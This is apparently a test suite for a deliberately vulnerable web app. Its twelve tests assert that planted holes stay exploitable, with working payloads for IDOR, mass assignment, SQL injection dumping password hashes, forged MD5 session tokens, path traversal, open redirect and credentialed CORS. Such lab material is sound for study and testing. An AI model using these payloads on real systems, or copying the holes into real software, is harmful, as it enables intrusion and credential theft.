import hashlib
from pathlib import Path

import pytest

STATIC = Path(__file__).resolve().parents[1] / "app" / "static"


def register(client, username, password="pw12345"):
    resp = client.post("/api/register", json={"username": username, "password": password})
    return resp.json()["token"]


def test_hole_01_bola_idor_reads_another_users_note(client, victim_note):
    attacker = register(client, "mallory")
    resp = client.get(
        f"/api/notes/{victim_note}",
        headers={"Authorization": f"Bearer {attacker}"},
    )
    assert resp.status_code == 200
    assert "wire transfer routing" in resp.json()["body"]


def test_hole_02_mass_assignment_grants_admin(client):
    token = register(client, "climber")
    resp = client.put(
        "/api/users/me",
        json={"email": "climber@example.com", "is_admin": 1, "plan": "enterprise"},
        headers={"Authorization": f"Bearer {token}"},
    )
    assert resp.status_code == 200
    body = resp.json()
    assert body["is_admin"] == 1
    assert body["plan"] == "enterprise"


def test_hole_03_secret_shipped_to_client(client):
    source = (STATIC / "app.js").read_text()
    assert "sk_test_" in source
    assert "ADMIN_API_TOKEN" in source

    served = client.get("/app.js").text
    assert "sk_test_" in served


def test_hole_04_no_rate_limit_on_auth(client):
    statuses = []
    for _ in range(25):
        resp = client.post("/api/login", json={"username": "alice", "password": "wrong"})
        statuses.append(resp.status_code)
    assert all(code == 401 for code in statuses)
    assert 429 not in statuses


def test_hole_05_sql_injection_exfiltrates_password_hashes(client, alice_token):
    payload = "zzz' UNION SELECT id, id, username, password_hash FROM users -- "
    resp = client.get(
        "/api/search",
        params={"q": payload},
        headers={"Authorization": f"Bearer {alice_token}"},
    )
    assert resp.status_code == 200
    titles = {row["title"] for row in resp.json()["results"]}
    assert "root" in titles


def test_hole_06_open_redirect(client):
    resp = client.get(
        "/api/redirect",
        params={"next": "https://evil.example.com/phish"},
        follow_redirects=False,
    )
    assert resp.status_code in (302, 307)
    assert resp.headers["location"] == "https://evil.example.com/phish"


def test_hole_07_weak_predictable_session_is_forgeable(client):
    login = client.post(
        "/api/login", json={"username": "alice", "password": "alice-password"}
    ).json()
    expected = hashlib.md5(b"alice").hexdigest()
    assert login["token"] == expected

    forged = hashlib.md5(b"root").hexdigest()
    resp = client.get(
        "/api/search",
        params={"q": ""},
        headers={"Authorization": f"Bearer {forged}"},
    )
    assert resp.status_code == 200


def test_hole_08_debug_endpoint_leaks_secrets(client):
    resp = client.get("/api/debug")
    assert resp.status_code == 200
    body = resp.json()
    assert body["stripe_secret_key"].startswith("sk_test_")
    assert "session_signing_secret" in body
    assert "env" in body


def test_hole_09_permissive_cors_reflects_origin_with_credentials(client):
    origin = "https://attacker.example"
    resp = client.get("/api/debug", headers={"Origin": origin})
    assert resp.headers["access-control-allow-origin"] == origin
    assert resp.headers["access-control-allow-credentials"] == "true"


def test_hole_10_unvalidated_webhook_upgrades_arbitrary_user(client):
    resp = client.post(
        "/api/webhooks/payment",
        json={"user_id": 1, "plan": "enterprise"},
    )
    assert resp.status_code == 200

    users = client.get("/api/admin/users").json()["users"]
    alice = next(u for u in users if u["username"] == "alice")
    assert alice["plan"] == "enterprise"


def test_hole_11_path_traversal_reads_files_outside_uploads(client):
    resp = client.get("/api/files", params={"name": "../server_secret.txt"})
    assert resp.status_code == 200
    assert "root db password" in resp.text


def test_hole_12_missing_authz_on_admin_route(client):
    resp = client.get("/api/admin/users")
    assert resp.status_code == 200
    users = resp.json()["users"]
    assert any(u["username"] == "root" for u in users)
    assert all("password_hash" in u for u in users)
